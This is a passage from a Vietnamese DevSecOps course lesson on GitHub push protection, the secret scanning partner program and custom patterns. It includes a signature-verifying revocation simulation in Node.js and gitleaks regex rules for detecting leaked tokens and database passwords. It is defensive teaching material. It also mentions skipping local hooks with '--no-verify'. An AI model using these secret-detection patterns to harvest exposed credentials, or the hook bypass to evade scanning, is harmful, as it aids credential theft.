<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">GitHub phát hiện</span><span class="lz-d">Chuỗi khớp mẫu của đối tác ở nguồn công khai (mã, bình luận, wiki, gist, log Actions công khai, gói npm…).</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Gửi POST có chữ ký</span><span class="lz-d">Mảng JSON gồm <code>token</code>, <code>type</code>, <code>url</code>, <code>source</code>.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Đối tác kiểm chữ ký</span><span class="lz-d">ECDSA đường cong P-256 với SHA-256 trên đúng thân yêu cầu.</span></div><div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Đối tác tự quyết</span><span class="lz-d">Thu hồi, báo chủ khoá, hoặc chỉ cảnh báo.</span></div></div>
<p>Ô số 4 là điều hay bị hiểu sai. Tài liệu nói cách xử lý là việc của đối tác. <strong>Đừng giả định khoá đã bị thu hồi.</strong> GitHub chỉ khuyên đối tác coi mọi khoá được gửi tới là đã lộ. Khoá do bạn tự đặt (mật khẩu database, <code>JWT_SECRET</code>) thì chẳng có đối tác nào để báo.</p>
<p><strong>Chữ ký số</strong> giống con dấu niêm phong: GitHub ký bằng khoá riêng, bạn kiểm bằng khoá công khai lấy ở <code>https://api.github.com/meta/public_keys/secret_scanning</code>, chọn đúng khoá theo header <code>Github-Public-Key-Identifier</code>; chữ ký nằm ở <code>Github-Public-Key-Signature</code>. Không kiểm thì <strong>kẻ xấu</strong> gửi danh sách giả vào địa chỉ của bạn để thu hồi khoá của khách, hay để dò xem chuỗi nào là khoá thật.</p>

<h3>Chạy thử bước 2: đóng vai nhà phát hành khoá</h3>
<p>LabFlow phát khoá cho thiết bị, nên LabFlow chính là "nhà phát hành". Script dựng hai máy chủ trên <code>127.0.0.1</code> cổng 20350 và 20351, tự đóng khi xong.</p>
<p>📄 <code>dso24/02-doi-tac.mjs</code></p>
<pre><code class="language-javascript">// MÔ PHỎNG chương trình đối tác: "GitHub" ký và gửi khoá bị lộ, nhà phát hành (LabFlow) kiểm rồi thu hồi.
import http from 'node:http';
import crypto from 'node:crypto';
import { newToken, validChecksum, mask, sha256 } from './lib.mjs';

console.log('MÔ PHỎNG (không phải GitHub thật) — tên header và trường theo tài liệu Secret scanning partner program');

// ---------- phía "GitHub": giữ khoá riêng, công bố khoá công khai ----------
const gh = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
const keys = http.createServer((req, res) =&gt; {
  const key = gh.publicKey.export({ type: 'spki', format: 'pem' });
  res.end(JSON.stringify({ public_keys: [{ key_identifier: 'demo-1', key, is_current: true }] }));
});

// ---------- phía nhà phát hành khoá ----------
const live = newToken();
const db = new Map([[sha256(live), { owner: 'nhóm 3', revoked: false }]]);   // chỉ lưu hash

const partner = http.createServer(async (req, res) =&gt; {
  const chunks = [];
  for await (const c of req) chunks.push(c);
  const raw = Buffer.concat(chunks);                      // đúng từng byte, KHÔNG parse trước
  const { public_keys } = await (await fetch('http://127.0.0.1:20350/')).json();
  const k = public_keys.find((x) =&gt; x.key_identifier === req.headers['github-public-key-identifier']);
  const sig = Buffer.from(req.headers['github-public-key-signature'] ?? '', 'base64');
  if (!k || !crypto.verify('sha256', raw, k.key, sig)) return res.writeHead(401).end('[]');

  const feedback = JSON.parse(raw).map(({ token, type, source }) =&gt; {
    const row = validChecksum(token) ? db.get(sha256(token)) : undefined;
    if (row) {
      row.revoked = true;
      console.log(&#96;  thu hồi &#36;{mask(token)} của &#36;{row.owner} (thấy ở: &#36;{source})&#96;);
    }
    return { token_hash: sha256(token), token_type: type, label: row ? 'true_positive' : 'false_positive' };
  });
  res.end(JSON.stringify(feedback));
});

async function send(label, tokens, { signer = gh.privateKey, tamper = false } = {}) {
  let body = JSON.stringify(tokens.map((token) =&gt; ({
    token, type: 'labflow_device_token', url: 'https://example.invalid/blob/device.js', source: 'content',
  })));
  const signature = crypto.sign('sha256', Buffer.from(body), signer).toString('base64');
  if (tamper) body = body.replace('"content"', '"commit"');
  console.log(&#96;&#92;n== &#36;{label}&#96;);
  const res = await fetch('http://127.0.0.1:20351/', {
    method: 'POST', body, signal: AbortSignal.timeout(5000),
    headers: { 'Github-Public-Key-Identifier': 'demo-1', 'Github-Public-Key-Signature': signature },
  });
  const out = await res.json();
  console.log(&#96;  HTTP &#36;{res.status}  nhãn: &#36;{out.map((f) =&gt; f.label).join(', ') || '-'}&#96;);
}

const listen = (s, port) =&gt; new Promise((ok, no) =&gt; s.once('error', no).listen(port, '127.0.0.1', ok));
const timer = setTimeout(() =&gt; process.exit(1), 15_000);
try {
  await listen(keys, 20350);
  await listen(partner, 20351);
  const thief = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
  await send('kẻ lạ ký bằng khoá của họ', [live], { signer: thief.privateKey });
  await send('chữ ký thật nhưng thân bị sửa một chỗ', [live], { tamper: true });
  console.log(&#96;  token còn sống? &#36;{!db.get(sha256(live)).revoked}&#96;);
  await send('báo thật: một khoá của mình, một chuỗi chỉ giống mẫu', [live, newToken()]);
  console.log(&#96;  token còn sống? &#36;{!db.get(sha256(live)).revoked}&#96;);
} finally {
  clearTimeout(timer);
  keys.close(); partner.close();
  keys.closeAllConnections(); partner.closeAllConnections();
}</code></pre>
<pre><code class="language-bash">node dso24/02-doi-tac.mjs</code></pre>
<div class="out">MÔ PHỎNG (không phải GitHub thật) — tên header và trường theo tài liệu Secret scanning partner program

== kẻ lạ ký bằng khoá của họ
  HTTP 401  nhãn: -

== chữ ký thật nhưng thân bị sửa một chỗ
  HTTP 401  nhãn: -
  token còn sống? true

== báo thật: một khoá của mình, một chuỗi chỉ giống mẫu
  thu hồi lf_dev_**** của nhóm 3 (thấy ở: content)
  HTTP 200  nhãn: true_positive, false_positive
  token còn sống? false</div>
<ul><li>Chữ ký của người lạ và thân bị sửa đều nhận <code>401</code>; token vẫn sống.</li><li>Phải kiểm chữ ký trên <strong>byte gốc</strong>. Parse JSON rồi <code>JSON.stringify</code> lại có thể ra byte khác.</li><li>Cơ sở dữ liệu chỉ giữ <strong>hash</strong> (dấu vân tay một chiều) của token, vẫn tra và thu hồi được.</li><li>Phản hồi đúng/nhầm là <strong>tuỳ chọn</strong> (đăng ký qua email <code>secret-scanning@github.com</code>) và được trả trong phản hồi của đối tác cho yêu cầu cảnh báo, là mảng JSON gồm <code>token_raw</code> hoặc <code>token_hash</code> (chỉ một trong hai; hash phải là SHA-256), <code>token_type</code>, <code>label</code> (<code>true_positive</code> hoặc <code>false_positive</code>). Demo trả dạng <code>token_hash</code>. Đối tác có gửi dữ liệu này được nới timeout của yêu cầu lên 30 giây.</li><li>Điểm mô phỏng: máy chủ khoá công khai ở đây là của ta, không phải của GitHub.</li><li>Mã trạng thái <code>401</code> là lựa chọn của demo; tài liệu không quy định.</li></ul>
<p>Muốn tham gia thật, nhà cung cấp gửi email cho <code>secret-scanning@github.com</code> và nộp: tên loại khoá, biểu thức chính quy, một tài khoản thử, URL nhận tin. Đây là việc của công ty phát hành khoá, không phải của một đồ án.</p>

<h3>Mẫu tuỳ chỉnh: dạy máy nhận khoá của riêng bạn</h3>
<p>GitHub không biết khoá thiết bị LabFlow trông ra sao. <strong>Custom pattern</strong> (mẫu tuỳ chỉnh) cho bạn khai bằng <strong>regex</strong> (biểu thức chính quy: công thức mô tả hình dạng chuỗi). Bước dễ nhất lại nằm trước đó: <strong>thiết kế khoá cho dễ nhận</strong>.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">lf_dev_</span><span class="lz-v">Tiền tố riêng: nhìn là biết khoá của ai, loại gì.</span></div><div class="lz-layer"><span class="lz-k">30 ký tự ngẫu nhiên</span><span class="lz-v">Đủ khó đoán; sinh bằng <code>crypto</code>.</span></div><div class="lz-layer"><span class="lz-k">6 ký tự checksum</span><span class="lz-v">Mã tự kiểm: loại chuỗi gõ sai mà không cần hỏi database.</span></div></div>
<p>Ý tưởng này theo bài của GitHub (04/2021) về định dạng token mới của họ: tiền tố như <code>ghp</code>, dấu <code>_</code>, và checksum 32 bit ở sáu ký tự cuối. Tài liệu đối tác cũng khuyên tiền tố riêng, phần ngẫu nhiên đủ mạnh và checksum.</p>
<p>Trên GitHub, form mẫu tuỳ chỉnh có: <strong>Pattern name</strong>; <strong>Secret format</strong> (regex của phần khoá); <strong>Before secret</strong> và <strong>After secret</strong> (mặc định yêu cầu hai bên là đầu/cuối chuỗi hoặc ký tự không phải chữ-số); <strong>Additional match requirements</strong> (điều kiện khoá phải khớp hoặc không được khớp); và ô chuỗi thử. Động cơ regex là <strong>Hyperscan</strong>, chỉ hỗ trợ một phần cú pháp PCRE.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Viết + chuỗi thử</span><span class="lz-d">Khoá giả đúng định dạng và vài chuỗi gần giống.</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Save and dry run</span><span class="lz-d">Chạy nháp, xem tối đa 1000 kết quả; mức tổ chức chọn tối đa 10 repo.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Publish pattern</span><span class="lz-d">Bắt đầu sinh cảnh báo.</span></div><div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Bật push protection</span><span class="lz-d">Công tắc riêng, chỉ hiện sau khi publish.</span></div></div>
<p>Giới hạn theo tài liệu: 500 mẫu cho mỗi tổ chức hoặc doanh nghiệp, 100 cho mỗi repo; repo cần bật Secret Protection.</p>

<h3>Chạy thử bước 3: kiểm mẫu trước khi bật chặn</h3>
<p>Mẫu sai theo hai kiểu: <strong>bỏ sót</strong> thì khoá lọt, <strong>báo nhầm</strong> thì cả đội bị chặn vô cớ và học cách bấm bỏ qua. Như chuông báo cháy kêu vì khói bánh mì. Nên viết ca thử cho cả hai phía.</p>
<p>📄 <code>dso24/03-mau-tuy-chinh.mjs</code></p>
<pre><code class="language-javascript">// Thử "mẫu tuỳ chỉnh" trước khi bật: ca phải khớp, ca không được khớp.
import fs from 'node:fs';
import path from 'node:path';
import { run, newToken, validChecksum } from './lib.mjs';

// Ba ô của GitHub. Bản này dùng RegExp của JavaScript, GitHub dùng Hyperscan.
const BEFORE = '(?:^|[^0-9A-Za-z])';          // mặc định của GitHub: &#92;A|[^0-9A-Za-z]
const SECRET = 'lf_dev_[0-9A-Za-z]{36}';
const AFTER = '(?:$|[^0-9A-Za-z])';           // mặc định của GitHub: &#92;z|[^0-9A-Za-z]
const pattern = new RegExp(&#96;&#36;{BEFORE}(&#36;{SECRET})&#36;{AFTER}&#96;);
const loose = /lf_[0-9A-Za-z_]+/;

const t = newToken();
const cases = [
  ['gán trong mã', &#96;const T = "&#36;{t}";&#96;, true],
  ['trong .env', &#96;DEVICE_TOKEN=&#36;{t}&#96;, true],
  ['đứng một mình', t, true],
  ['tên biến', 'const lf_dev_count = 0;', false],
  ['ví dụ trong tài liệu', 'DEVICE_TOKEN=lf_dev_REPLACE_ME', false],
  ['thiếu một ký tự', t.slice(0, -1), false],
  ['dính chữ phía trước', &#96;x&#36;{t}&#96;, false],
];

const dir = path.resolve('tmp/dso24/pattern');
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(dir, { recursive: true });
cases.forEach(([, text], i) =&gt; fs.writeFileSync(path.join(dir, &#96;case&#36;{i}.txt&#96;), text + '&#92;n'));
const r = run(dir, 'gitleaks', ['dir', '.', '--config', path.join(import.meta.dirname, 'gitleaks.toml'),
  '--no-banner', '--log-level', 'error', '--redact', '--exit-code', '7',
  '--report-format', 'json', '--report-path', '-']);
if (![0, 7].includes(r.status)) throw new Error(&#96;gitleaks hỏng: &#36;{r.stderr}&#96;);
const found = new Set(JSON.parse(r.stdout)
  .filter((f) =&gt; f.RuleID === 'labflow-device-token').map((f) =&gt; path.basename(f.File)));

console.log('ca thử'.padEnd(24) + 'nên khớp  mẫu lỏng  mẫu chặt  gitleaks');
const yn = (b) =&gt; (b ? 'có' : '-').padEnd(10);
let wrongLoose = 0, wrongStrict = 0;
cases.forEach(([name, text, want], i) =&gt; {
  const a = loose.test(text), b = pattern.test(text);
  wrongLoose += a !== want; wrongStrict += b !== want;
  console.log(name.padEnd(24) + yn(want) + yn(a) + yn(b) + yn(found.has(&#96;case&#36;{i}.txt&#96;)));
});
console.log(&#96;&#92;nsố ca sai: mẫu lỏng &#36;{wrongLoose}/&#36;{cases.length}, mẫu chặt &#36;{wrongStrict}/&#36;{cases.length}&#96;);

const typo = t.slice(0, 10) + (t[10] === 'a' ? 'b' : 'a') + t.slice(11);
console.log(&#96;đổi 1 ký tự: mẫu vẫn khớp = &#36;{pattern.test(typo)}, checksum đúng = &#36;{validChecksum(typo)}&#96;);</code></pre>
<pre><code class="language-bash">node dso24/03-mau-tuy-chinh.mjs</code></pre>
<div class="out">ca thử                  nên khớp  mẫu lỏng  mẫu chặt  gitleaks
gán trong mã            có        có        có        có        
trong .env              có        có        có        có        
đứng một mình           có        có        có        có        
tên biến                -         có        -         -         
ví dụ trong tài liệu    -         có        -         -         
thiếu một ký tự         -         có        -         -         
dính chữ phía trước     -         có        -         -         

số ca sai: mẫu lỏng 4/7, mẫu chặt 0/7
đổi 1 ký tự: mẫu vẫn khớp = true, checksum đúng = false</div>
<p>Mẫu lỏng <code>lf_[0-9A-Za-z_]+</code> khớp cả tên biến. Mẫu chặt đúng bảy ca. Dòng cuối cho thấy regex không tính được checksum: đổi một ký tự mẫu vẫn khớp. Checksum dùng ở phía bạn (máy chủ, đối tác, bước lọc sau).</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Hyperscan hay tài khoản GitHub):</strong> cột "mẫu chặt" dùng RegExp của JavaScript. Chỉ dán chuỗi <code>SECRET</code> vào ô <strong>Secret format</strong>; giữ nguyên Before/After mặc định (<code>BEFORE</code> và <code>AFTER</code> trong tệp là bản viết lại cho JavaScript, không phải giá trị của GitHub). Rồi chạy dry run. <strong>Đạt khi:</strong> kết quả dry run chỉ gồm những chỗ bạn nhận ra là khoá.</p></div>

<h3>Cổng này KHÔNG bắt được gì</h3>
<table><thead><tr><th>Trường hợp</th><th>Vì sao lọt</th><th>Lớp bù</th></tr></thead><tbody>
<tr><td>Mật khẩu tự đặt, chuỗi bất kỳ</td><td>Không có hình dạng đặc trưng. Push protection chỉ chặn một phần các mẫu dễ nhận nhất</td><td>Không viết khoá trong mã; quy tắc theo tên biến; review</td></tr>
<tr><td>Token định dạng cũ</td><td>Tài liệu: push protection có thể không áp dụng cho token đời cũ</td><td>Xoay sang định dạng mới</td></tr>
<tr><td>Push quá lớn</td><td>Quét có thể hết giờ và không chặn; repo công khai: push lớn hơn 50 MB bị bỏ qua</td><td>Quét lại ở CI (bài 2.2)</td></tr>
<tr><td>Hơn 1000 khoá đã có cảnh báo từ trước trong một push</td><td>Tài liệu: không chặn</td><td>Dọn nợ cũ</td></tr>
<tr><td>Cặp ID + khoá nằm tách nhau</td><td>Mẫu cặp chỉ nhận khi cả hai cùng tệp, cùng đẩy lên một repo</td><td>Quét định kỳ, công cụ khác</td></tr>
<tr><td>Khoá đi đường khác Git</td><td>Image, log trên máy chủ, tin nhắn chat</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">Bài 2.3</a></td></tr>
</tbody></table>
<p>Vì thế cổng này <strong>không thay</strong> hook và CI quét. Nó là lớp ở giữa.</p>

<h3>Loại trừ thư mục: tiện, và là cửa sau nếu không canh</h3>
<p>Tệp <code>.github/secret_scanning.yml</code> với khoá <code>paths-ignore</code> loại thư mục khỏi secret scanning; tài liệu nói việc loại trừ áp cả cho push protection. Cảnh báo ở đó bị đóng với lý do "ignored by configuration". Tối đa 1000 mục; tệp lớn hơn 1 MB bị bỏ qua cả tệp.</p>
<pre><code class="language-yaml"># Đặt tại .github/secret_scanning.yml
paths-ignore:
  - "test/fixtures/**"   # khoá GIẢ cho test; không được để khoá thật ở đây</code></pre>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — thêm <code>paths-ignore</code> rộng cho hết đỏ.</strong> Ghi <code>"src/**"</code> hay cả thư mục cấu hình là tắt cổng đúng chỗ khoá hay nằm nhất. Ai sửa được tệp này thì tắt được cổng. Cách tránh: chỉ loại thư mục dữ liệu giả, hẹp nhất có thể; đặt <code>CODEOWNERS</code> (người bắt buộc duyệt theo đường dẫn) cho tệp này và bật quy tắc yêu cầu họ duyệt.</p></div>

<h3>Nếu… thì sao</h3>
<ul>
<li><strong>Bị chặn thì khoá đã lộ chưa?</strong> Lần đẩy đó bị từ chối nên khoá chưa vào repo. Nhưng nếu nó từng đi nơi khác (nhánh đẩy trước khi bật cổng, chat, log) thì coi như đã lộ.</li>
<li><strong>Đã đẩy lên repo công khai rồi mới thấy cảnh báo?</strong> Thu hồi trước. Kẻ xấu cũng có máy quét chạy trên mã công khai. Kịch bản đầy đủ ở <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">bài 2.5</a>.</li>
<li><strong>Workflow in khoá ra log của repo công khai?</strong> <code>action_logs</code> là một nguồn GitHub báo cho đối tác. Vụ tj-actions/changed-files (CVE-2025-30066, 03/2025) làm lộ bí mật trong log CI: cổng lúc push không ngăn được loại này. Cách phòng và xử lý:
<ul><li><strong>Ghim action bên thứ ba theo commit SHA đầy đủ</strong> (40 ký tự), ví dụ <code>uses: owner/action@SHA_40_KY_TU</code>, thay cho tag như <code>@v4</code>: tag có thể bị trỏ sang mã khác. Xem mã tại SHA đó trước khi ghim.</li>
<li><strong>Cấp quyền và secret tối thiểu cho job</strong>: khai <code>permissions:</code> hẹp (ví dụ chỉ <code>contents: read</code>), chỉ truyền secret vào đúng bước cần dùng.</li>
<li><strong>Xoay mọi bí mật đã xuất hiện trong log</strong>. Xoá log không đủ, vì có thể đã có người đọc.</li></ul></li>
<li><strong>Cả đội bấm bỏ qua liên tục?</strong> Đó là tín hiệu mẫu quá lỏng hoặc test đang chứa chuỗi giống khoá thật. Sửa nguồn, đừng sửa thói quen bằng lời nhắc.</li>
</ul>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Tổ chức bật mặc định cho repo mới; đội bảo mật theo dõi số repo còn thiếu.</li>
<li>Bỏ qua phải qua người duyệt với repo quan trọng; <strong>security champion</strong> (người đầu mối bảo mật của đội) rà lượt bỏ qua mỗi tuần.</li>
<li>Cảnh báo khoá còn sống có hạn xử lý ngắn, có người nhận; "đóng" phải kèm bằng chứng đã thu hồi.</li>
<li>Khách hàng hỏi bằng chứng tuân thủ thì đưa cấu hình đang bật, audit log, danh sách ngoại lệ.</li>
<li>Dự án dùng GitLab hay Azure DevOps có tính năng tương tự hoặc dùng hook phía máy chủ; tên gói và điều kiện khác nhau, kiểm tài liệu của đúng nền tảng. Xem thêm khoá <a href="/courses/jenkins-gitlab-ci">Jenkins và GitLab CI</a> (đang soạn).</li>
</ul>
<p><strong>Tuần đầu làm intern</strong> bạn dễ gặp nhất: <code>git push</code> bị từ chối. Đừng bấm bỏ qua để kịp giờ. Đọc vị trí, bỏ khoá khỏi commit, báo người hướng dẫn nếu đó là khoá thật.</p>
<div class="note-ct"><p><strong>Với cuongthai.com</strong> (một VPS, Docker Compose, bí mật trong tệp <code>.env</code> trên VPS, GitHub Actions chạy lint và typecheck): push protection cho người dùng chỉ che các lần đẩy lên repo công khai. Repo riêng tư của tài khoản cá nhân thường không có cảnh báo phía GitHub. Việc đáng làm là hook gitleaks cộng một job quét trên PR (đề xuất, không khẳng định đã làm); tự viết pre-receive chỉ đáng khi bạn tự giữ máy chủ Git. Khi có tổ chức, nhiều người và repo riêng cần dấu vết bỏ qua thì mới nên tính tới gói trả phí.</p></div>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>(Intern/fresher) Push protection khác secret scanning thế nào?</strong><br>Trả lời mẫu: push protection chặn trước khi khoá vào repo; secret scanning tìm khoá đã nằm trong repo và tạo cảnh báo. <em>Đào sâu:</em> vì sao đã có hook mà vẫn cần? (Hook nằm ở máy người dùng: <code>git commit --no-verify</code> bỏ được pre-commit, <code>git push --no-verify</code> chỉ bỏ pre-push; và máy mới có thể chưa cài hook.) <em>Hay sai:</em> "bật rồi thì không bao giờ lộ".</p>
<p><strong>(Intern/fresher) Push bị chặn vì khoá ở commit thứ ba tính từ trên xuống, làm gì?</strong><br>Trả lời mẫu: viết lại commit đó bằng rebase tương tác (hoặc gộp các commit chưa đẩy), rồi đẩy lại; nếu khoá thật đã đi nơi khác thì thu hồi. <em>Đào sâu:</em> vì sao commit mới xoá khoá không đủ? <em>Hay sai:</em> xoá dòng, commit thêm, đẩy lại.</p>
<p><strong>(1–2 năm) Thiết kế quy trình bỏ qua cho đội 20 người.</strong><br>Trả lời mẫu: bật ở mức repo/tổ chức để có dấu vết; delegated bypass cho repo quan trọng; lý do bắt buộc; rà hằng tuần cả cảnh báo đã đóng; đo số lượt bỏ qua. <em>Đào sâu:</em> vì sao không cấm bỏ qua hoàn toàn? <em>Hay sai:</em> chỉ nói "bật push protection".</p>
<p><strong>(3+ năm) Bạn phát hành API key cho khách. Làm gì để khoá lộ bị xử lý nhanh?</strong><br>Trả lời mẫu: tiền tố + checksum; lưu hash; API thu hồi tự động; mẫu tuỳ chỉnh nội bộ; đăng ký chương trình đối tác; endpoint kiểm chữ ký, chịu được lô lớn, báo chủ khoá. <em>Đào sâu:</em> tự thu hồi ngay có rủi ro gì? (Làm sập hệ thống của khách đang chạy; cần chính sách và thông báo.) <em>Hay sai:</em> quên xác thực người gửi.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>node dso24/01-chan-push.mjs</code>. Trước khi đọc bảng giải thích, tự ghi vì sao lượt 5 bị chặn.</li>
<li>Trong <code>pre-receive.mjs</code>, xoá <code>'--ignore-gitleaks-allow', </code> rồi chạy lại. Xem lượt 11, sau đó trả cờ về.</li>
<li>Thêm vào <code>gitleaks.toml</code> một quy tắc <code>id = "labflow-db-password"</code>, <code>regex</code> bắt giá trị gán cho <code>DB_PASSWORD</code> (ít nhất 8 ký tự), <code>secretGroup = 1</code>, <code>keywords = ["db_password"]</code>. Chạy lại, xem lượt 10.</li>
<li>Trong <code>03-mau-tuy-chinh.mjs</code>, đặt <code>AFTER = ''</code> và thêm ca <code>['dính chữ phía sau', &#96;&#36;{t}x&#96;, false]</code>. Dự đoán cột "mẫu chặt" trước khi chạy.</li>
<li>Tuỳ chọn, trên GitHub: kiểm "Push protection for yourself" đang bật. Không đẩy khoá thật để thử.</li>
</ol><p><strong>Đạt khi:</strong> bước 2 lượt 11 chuyển thành <code>ĐẨY ĐƯỢC</code>; bước 3 lượt 10 chuyển thành <code>BỊ TỪ CHỐI</code> với <code>labflow-db-password</code>; bước 4 ca "dính chữ phía sau" bị mẫu chặt khớp nhầm.</p>
<p><strong>Đáp án bước 3 — tự viết và chạy thử xong mới đọc tiếp.</strong> Thêm vào cuối <code>gitleaks.toml</code>:</p>
<pre><code class="language-text">[[rules]]
id = "labflow-db-password"
regex = '''(?i)db_password&#92;s*[=:]&#92;s*["']([^"'&#92;s]{8,})["']'''
secretGroup = 1
keywords = ["db_password"]</code></pre>
<p><code>(?i)</code>: không phân biệt hoa thường. <code>&#92;s*[=:]&#92;s*</code>: dấu <code>=</code> hoặc <code>:</code>, có hay không có khoảng trắng. <code>["']</code>: dấu nháy mở và đóng. <strong>Nhóm bắt số 1</strong> là cặp ngoặc tròn <code>([^"'&#92;s]{8,})</code>: ít nhất 8 ký tự không phải nháy hay khoảng trắng. <code>secretGroup = 1</code> bảo gitleaks chỉ coi phần này là bí mật. Với dòng <code>DB_PASSWORD = "labflow2026"</code>, nhóm 1 là <code>labflow2026</code>. Giới hạn: giá trị không có dấu nháy (kiểu <code>.env</code>) sẽ lọt.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">Secret scanning (quét bí mật)</span><span class="v">GitHub tìm khoá đã nằm trong repo và tạo cảnh báo.</span></div><div class="kv"><span class="k">Push protection (chặn khi đẩy)</span><span class="v">Từ chối lần đẩy chứa khoá nhận ra được.</span></div><div class="kv"><span class="k">Bypass (bỏ qua lớp chặn)</span><span class="v">Cho đẩy dù bị phát hiện, kèm lý do.</span></div><div class="kv"><span class="k">Delegated bypass (uỷ quyền cho qua)</span><span class="v">Phải xin người được chỉ định duyệt.</span></div><div class="kv"><span class="k">Partner program (chương trình đối tác)</span><span class="v">GitHub gửi khoá lộ công khai cho nhà phát hành.</span></div><div class="kv"><span class="k">Custom pattern (mẫu tuỳ chỉnh)</span><span class="v">Regex nhận loại khoá của riêng bạn.</span></div><div class="kv"><span class="k">pre-receive (hook trước khi nhận)</span><span class="v">Script phía kho nhận, có quyền từ chối lần đẩy.</span></div><div class="kv"><span class="k">Audit log (nhật ký kiểm toán)</span><span class="v">Sổ ghi ai làm gì, lúc nào.</span></div></div>

<h3>📌 Tóm tắt</h3>
<ul><li>Push protection chặn ở máy nhận; secret scanning tìm thứ đã vào; cảnh báo đối tác đi tới nhà phát hành khoá.</li><li>Khoá nằm ở commit nào thì phải viết lại commit đó; thêm commit xoá là không đủ.</li><li>Bỏ qua phải có lý do, có người, có hạn và có người rà, kể cả cảnh báo đã đóng.</li><li>Đối tác tự quyết cách xử lý: đừng giả định khoá đã bị thu hồi.</li><li>Thiết kế khoá có tiền tố và checksum, thử mẫu cả ca đúng lẫn ca sai trước khi bật chặn.</li><li>Cổng chỉ bắt thứ nó có mẫu và có giới hạn kích thước: vẫn cần hook, CI quét và không viết khoá vào mã.</li></ul>
<a class="link-card" href="https://docs.github.com/en/code-security/secret-scanning/introduction/about-secret-scanning" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — About secret scanning</span><span class="lc-sub">Quét những gì và ai được dùng.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/secret-scanning/introduction/about-push-protection" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — About push protection</span><span class="lc-sub">Hai loại push protection, đường nào được che, lý do bỏ qua.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/how-tos/secure-your-secrets/work-with-leak-prevention/push-protection-on-the-command-line" target="_blank" rel="noopener">
  <span class="lc-ico">⌨️</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Push protection on the command line</span><span class="lc-sub">Các bước gỡ khoá khỏi commit mới nhất và commit cũ hơn.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/concepts/secret-security/delegated-bypass" target="_blank" rel="noopener">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Delegated bypass</span><span class="lc-sub">Ai được duyệt, yêu cầu hết hạn khi nào.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/secret-scanning/secret-scanning-partnership-program/secret-scanning-partner-program" target="_blank" rel="noopener">
  <span class="lc-ico">🤝</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secret scanning partner program</span><span class="lc-sub">Thân yêu cầu, header chữ ký và mã mẫu kiểm chữ ký.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/reference/secret-security/custom-patterns" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Custom patterns reference</span><span class="lc-sub">Các ô của form, Hyperscan, giới hạn số mẫu.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/reference/secret-security/secret-scanning-scope" target="_blank" rel="noopener">
  <span class="lc-ico">📏</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secret scanning detection scope</span><span class="lc-sub">Giới hạn của push protection: số khoá, kích thước push, token cũ.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security/how-tos/secure-your-secrets/customize-leak-detection/exclude-folders-and-files" target="_blank" rel="noopener">
  <span class="lc-ico">🚫</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Exclude folders and files</span><span class="lc-sub">Cú pháp secret_scanning.yml và giới hạn.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/rest/secret-scanning/secret-scanning" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — REST API for secret scanning</span><span class="lc-sub">Trường cảnh báo, hide_secret, quyền cần có.</span></span>
</a>
<a class="link-card" href="https://github.blog/engineering/platform-security/behind-githubs-new-authentication-token-formats/" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">GitHub Blog — New authentication token formats (2021)</span><span class="lc-sub">Vì sao token có tiền tố và checksum.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 — tj-actions/changed-files</span><span class="lc-sub">Vụ action bị chèn mã làm lộ bí mật trong log CI.</span></span>
</a>
</div>
`,
    },
    {
      title: "2.5 — A secret leaked: the rotate-first playbook|||2.5 — Bí mật đã lộ: kịch bản thu hồi trước",
      slug: "dso-2-5-lo-roi",
      type: "LESSON",
      isFreePreview: true,
      description: "Kịch bản xử lý khi bí mật đã lộ: thu hồi/xoay theo từng loại, cắt phiên đang mở, đọc nhật ký sử dụng, vì sao viết lại lịch sử Git không đủ, và rút quy tắc chặn mới.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.5 · The playbook for a leaked secret</span>
<h2>Once a key has leaked, first make it stop opening the door; cleaning history comes later</h2>
